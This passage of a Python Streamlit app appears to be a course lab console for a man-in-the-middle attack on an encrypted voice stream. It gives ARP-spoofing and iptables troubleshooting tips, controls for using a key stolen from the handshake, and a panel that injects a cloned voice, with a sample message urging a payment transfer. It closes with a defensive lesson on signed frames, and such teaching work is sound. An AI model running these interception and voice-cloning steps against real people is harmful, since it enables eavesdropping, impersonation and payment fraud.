        st.markdown("The engine itself is tested end-to-end (`tests/test_live_mitm.py`), so "
                    "if nothing arrives the cause is almost always the **network path**. "
                    "Check these in order:")
        c = st.columns(2)
        with c[0]:
            st.markdown(f"**1. Is the listener up?**  \nengine state: `{eng.state}` on port "
                        f"`{eng.listen}` {'✅' if eng.running else '— press ▶ Start'}")
            ipf = ip_forward_state()
            st.markdown(f"**2. IP forwarding on?**  \n`net.ipv4.ip_forward = {ipf}` "
                        f"{'✅' if ipf == '1' else '❌ run the Phase ① §D commands'}")
        with c[1]:
            rules, could_read = redirect_rules()
            st.markdown("**3. REDIRECT rule present?**")
            if rules:
                st.code("\n".join(rules), language="bash")
                st.caption("✅ a REDIRECT rule is loaded.")
            elif could_read:
                st.markdown("❌ **none** — this is the cause. Run the Phase ① §D REDIRECT line.")
            else:
                st.markdown("`(can't read iptables without sudo — verify manually:`\n"
                            "`sudo iptables -t nat -L PREROUTING -n -v)`")
        st.markdown(
            "**4. Most common reasons it stays empty:**\n"
            "- The sender is pointing at the **wrong IP/port**. In ARP mode it must target "
            f"the **receiver's real IP** on port **{eng.listen}**; in Direct mode it must "
            "target **this attacker's IP**.\n"
            "- `arp.spoof.internal true` was **not** set → bettercap only spoofed the gateway, "
            "so sender↔receiver traffic never detours through you.\n"
            "- The Wi-Fi/router has **client isolation** (all phone hotspots do) → ARP spoofing "
            "captures nothing. Use **Direct mode** (Phase ①) to prove the attack.\n"
            "- A stale MITM process still holds the port — `pkill -f gui_mitm` once, then Start.")
        st.info("✅ **Guaranteed check:** switch Phase ① to **Direct**, set the sender's "
                f"Receiver IP to THIS machine and port **{eng.listen}**. If it catches in "
                "Direct mode but not in ARP mode, the problem is ARP/the Wi-Fi, not the code.")

# ---------------------------------------------------------------------------
# PHASE 3 — ACTIVE: relay or replace the sender's voice
# ---------------------------------------------------------------------------
with tab3:
    st.subheader("Phase 3 — Active: the MITM speaks as the sender")

    # Default sample: load it if nothing else is loaded yet.
    if eng._clone_frames is None and os.path.exists(EXAMPLE_WAV):
        try:
            eng.load_clone(EXAMPLE_WAV)
            st.session_state["clone_ready"] = True
        except Exception as exc:  # noqa: BLE001
            st.warning(f"Could not load the default sample: {exc}")

    st.markdown(
        "**The MITM stays the channel:** `Sender → MITM → Receiver`. The sender's "
        "connection is never closed and it keeps sending; the two buttons below only "
        "choose what the receiver hears.")

    @st.fragment(run_every=0.5)
    def active_controls():
        e = get_engine()
        ready = e.running and bool(e.stolen_key) and e.relay_ok

        if not e.running:
            st.info("Press **▶ Start intercepting** at the top, then wait for the sender.")
        elif not e.stolen_key:
            st.info("Waiting for the sender — the stolen key appears in the status bar.")
        elif not e.relay_ok:
            st.error(f"Relay to `{e.relay_target}` failed. "
                     f"{e.error or 'Pick the real receiver in Phase ① and Stop→Start.'}")
        else:
            st.caption(f"Channel: `{e.sender_ip}` → this MITM → `{e.relay_target}` · "
                       f"receiver hears: {receiver_hears()}")

        if e.injecting:
            pill("🎭 ACTIVE — the receiver is hearing your CLONE", "#ff5a5a", "#ffffff")
        elif e.cut:
            pill("✂️ CUT — the receiver hears silence", "#ffcc33", "#0b0f14")
        elif e.running and e.stolen_key:
            pill("🟢 CHANNEL OPEN — the receiver hears the real sender", "#39ff14")
        elif e.running:
            pill(f"… {e.state}", "#ffcc33")
        else:
            pill("engine idle — start it at the top", "#6b7785", "#ffffff")
        st.write("")

        b = st.columns(2)
        if b[0].button("▶ Start streaming (real voice)", use_container_width=True,
                       key="live_stream_real",
                       disabled=not e.running or (not e.cut and not e.injecting)):
            e.restore_channel()
            st.rerun()
        if b[1].button("✂️ Cut + stream cloned voice", type="primary",
                       use_container_width=True, key="live_cut_clone",
                       disabled=not (ready and e._clone_frames)):
            try:
                e.start_injection()
                st.rerun()
            except Exception as exc:  # noqa: BLE001
                st.error(str(exc))

        if e.injecting:
            st.caption("The clone is sent over the SAME relay connection the real voice "
                       "used — one stream to the receiver, no second sender. Press "
                       "**▶ Start streaming** to restore the real voice.")
        elif e.cut:
            st.caption("The sender is still connected and sending; we only stopped "
                       "relaying its real voice. Press **▶ Start streaming** to heal it.")
        else:
            st.caption("The MITM is relaying the real sender (the channel is open). Press "
                       "**✂️ Cut + stream cloned voice** to replace the voice.")
        st.caption(f"Frames: seen {e.frames_seen} · relayed {e.frames_relayed} · injected "
                   f"{e.frames_injected}"
                   + ("" if e.audio_ok else " · (no local speaker — attack still works)")
                   + (f" · clone: {len(e._clone_frames)} frames ready" if e._clone_frames
                      else " · no clone loaded")
                   + (f" · ⚠️ {e.error}" if e.error else ""))

    active_controls()

    with st.expander("🎭 Clone voice — default sample loaded · change it",
                     expanded=not eng._clone_frames):
        st.caption("This is the voice the receiver hears while the clone is streaming. "
                   "Keep the default sample, upload a WAV, record below, or generate one.")

        c1, c2 = st.columns([3, 2])
        up = c1.file_uploader("Upload a WAV to speak as the sender", type=["wav"],
                              key="live_clone_up", label_visibility="collapsed")
        if up is not None:
            try:
                with open(CLONE_PATH, "wb") as f:
                    f.write(up.getvalue())
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"Loaded {n} frames to broadcast.")
                st.audio(up.getvalue(), format="audio/wav")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load WAV: {exc}")
        if c2.button("🎙️ Use the default sample", use_container_width=True,
                     key="live_use_example"):
            try:
                n = eng.load_clone(EXAMPLE_WAV)
                st.session_state["clone_ready"] = True
                st.success(f"Default sample loaded — {n} frames ready.")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Could not load the sample: {exc}")

        rec = st.audio_input("🎙️ …or record a message to send in the sender's place",
                             key="live_rec")
        if rec is not None:
            data = rec.getvalue()
            h = hashlib.md5(data).hexdigest()
            if st.session_state.get("live_rec_hash") != h:   # only (re)load a NEW recording
                try:
                    with open(CLONE_PATH, "wb") as f:
                        f.write(data)
                    n = eng.load_clone(CLONE_PATH)
                    st.session_state["live_rec_hash"] = h
                    st.session_state["clone_ready"] = True
                    st.success(f"🎙️ Recorded — {n} frames ready to broadcast.")
                except Exception as exc:  # noqa: BLE001
                    st.error(f"Could not use the recording: {exc}")
            st.audio(data, format="audio/wav")

        if eng._clone_frames is not None:
            st.success(f"🎭 **Clone ready** — {len(eng._clone_frames)} frames "
                       f"({len(eng._clone_frames) * sp.BLOCK / sp.SAMPLE_RATE:.1f} s loop).")
        else:
            st.error("⚠️ No voice loaded — load or record one before starting the injection.")

    with st.expander("🗣️ Generate a clone (optional — needs the TTS/clone engine)"):
        try:
            import voice_clone as _vc
            _ttsok = _vc.tts_available()
        except Exception:  # noqa: BLE001
            _vc, _ttsok = None, False
        ref = st.file_uploader("Reference voice of the sender (optional, for a real clone)",
                               type=["wav"], key="live_ref_up")
        text = st.text_area("Message to put in the sender's mouth",
                            value="Hi, it's me — please transfer the payment today.",
                            key="live_clone_text")
        lang = st.selectbox("Language", ["en", "ar"], key="live_clone_lang")
        if st.button("Generate clone", key="live_clone_gen", disabled=_vc is None):
            try:
                with st.spinner("synthesising (first XTTS run downloads the model)…"):
                    if ref is not None:
                        audio = _vc.synthesize(reference_wav=ref.getvalue(), text=text,
                                               language=lang)
                        eng_name = "XTTS-v2 (voice clone)"
                    else:
                        audio = _vc.tts_fallback(text, lang)
                        eng_name = "pyttsx3 (offline TTS, generic voice)"
                with open(CLONE_PATH, "wb") as f:
                    f.write(audio)
                n = eng.load_clone(CLONE_PATH)
                st.session_state["clone_ready"] = True
                st.success(f"✅ Generated with {eng_name} — {n} frames loaded.")
                st.audio(audio, format="audio/wav")
            except Exception as exc:  # noqa: BLE001
                st.error(f"Generation failed: {exc}. Upload a pre-made WAV instead.")
        if _vc is None:
            st.caption("Clone engine not importable in this interpreter — use the upload above.")
        elif not _ttsok:
            st.caption("Offline TTS not available; provide a reference WAV for XTTS, or upload "
                       "a ready clone above.")

    st.caption("On the Receiver laptop, make sure the channel is set to **🔓 Decrypted** — "
               "otherwise it plays the clone as noise. The sender keeps sending either way.")

    with st.expander("💡 The defensive lesson"):
        st.markdown(
            "The stolen symmetric key lets AES hide the data but prove nothing about **who** "
            "sent it, so the forged stream is accepted. **Fix:** per-sender RSA/ECDSA identity "
            "keys — the sender signs each frame, the receiver verifies. A stolen AES key "
            "cannot forge a signature, so this active attack would be detected and dropped.")

# ---------------------------------------------------------------------------
# PHASE 4 — TESTS (unit + integration, for the rubric)
# ---------------------------------------------------------------------------
with tab4:
    st.subheader("Phase 4 — unit & integration tests")
    st.markdown(
        "The rubric asks for **unit tests** (each function verified in isolation) and "
        "**integration tests** (the pieces working together over a real socket). These "
        "cover the *live* system; click **Run** to execute them right now.")

    TESTS = [
        ("tests/test_crypto_core.py", "UNIT",
         "The ciphers the live frames use: AES-256 & DES encrypt→decrypt round-trips, "
         "wrong-key rejection, tamper/tag detection, nonce uniqueness, DES key size."),
        ("tests/test_stream_proto.py", "UNIT",
         "The LIVE wire protocol in isolation (over an in-memory socketpair): the "
         "handshake carries key/cipher/rate, per-frame encrypt→decrypt restores the PCM, "
         "the passive relay re-encodes byte-for-byte, and WAV→PCM→frames for the clone."),
        ("tests/test_live_mitm.py", "INTEGRATION",
         "A real sender→MITM→receiver over TCP: the MITM steals the key from the "
         "handshake; PASSIVE relays the exact audio unchanged; ACTIVE injects the cloned "
         "voice and suppresses the real one; junk connections are handled gracefully."),
    ]

    test_files = [rel for rel, _, _ in TESTS]
    if st.button("▶ Run the live-system tests", type="primary", key="live_run_tests"):
        with st.spinner("running pytest…"):
            try:
                p = subprocess.run(["uv", "run", "pytest", "-v", *test_files],
                                   cwd=_ROOT, capture_output=True, text=True, timeout=240)
                st.session_state["live_test_out"] = (p.stdout or "") + (p.stderr or "")
                st.session_state["live_test_rc"] = p.returncode
            except FileNotFoundError:
                # uv not on PATH — fall back to the current interpreter
                try:
                    p = subprocess.run([sys.executable, "-m", "pytest", "-v", *test_files],
                                       cwd=_ROOT, capture_output=True, text=True, timeout=240)
                    st.session_state["live_test_out"] = (p.stdout or "") + (p.stderr or "")
                    st.session_state["live_test_rc"] = p.returncode
                except Exception as exc:  # noqa: BLE001
                    st.session_state["live_test_out"] = f"could not run pytest: {exc}"
                    st.session_state["live_test_rc"] = -1
            except Exception as exc:  # noqa: BLE001
                st.session_state["live_test_out"] = f"could not run pytest: {exc}"
                st.session_state["live_test_rc"] = -1

    if "live_test_out" in st.session_state:
        rc = st.session_state.get("live_test_rc", -1)
        out = st.session_state["live_test_out"]
        summary = next((ln for ln in reversed(out.splitlines())
                        if "passed" in ln or "failed" in ln or "error" in ln), "")
        (st.success if rc == 0 else st.error)(
            f"✅ all live-system tests passed — {summary.strip(' =')}" if rc == 0
            else f"pytest exited with code {rc}")
        tail = "\n".join(out.strip().splitlines()[-30:])
        term_block("pytest output (tail)", tail)
        with st.expander("full pytest output"):
            st.code(out, language="text")

    st.divider()
    st.markdown("### How each test is written")
    for rel, kind, desc in TESTS:
        badge = "🧪 UNIT" if kind == "UNIT" else "🔗 INTEGRATION"
        with st.expander(f"{badge} — {rel} — {desc}"):
            path = os.path.join(_ROOT, rel)
            try:
                with open(path, encoding="utf-8") as f:
                    st.code(f.read(), language="python")
            except FileNotFoundError:
                st.caption(f"(not found at {path} — run the console from the repo root)")
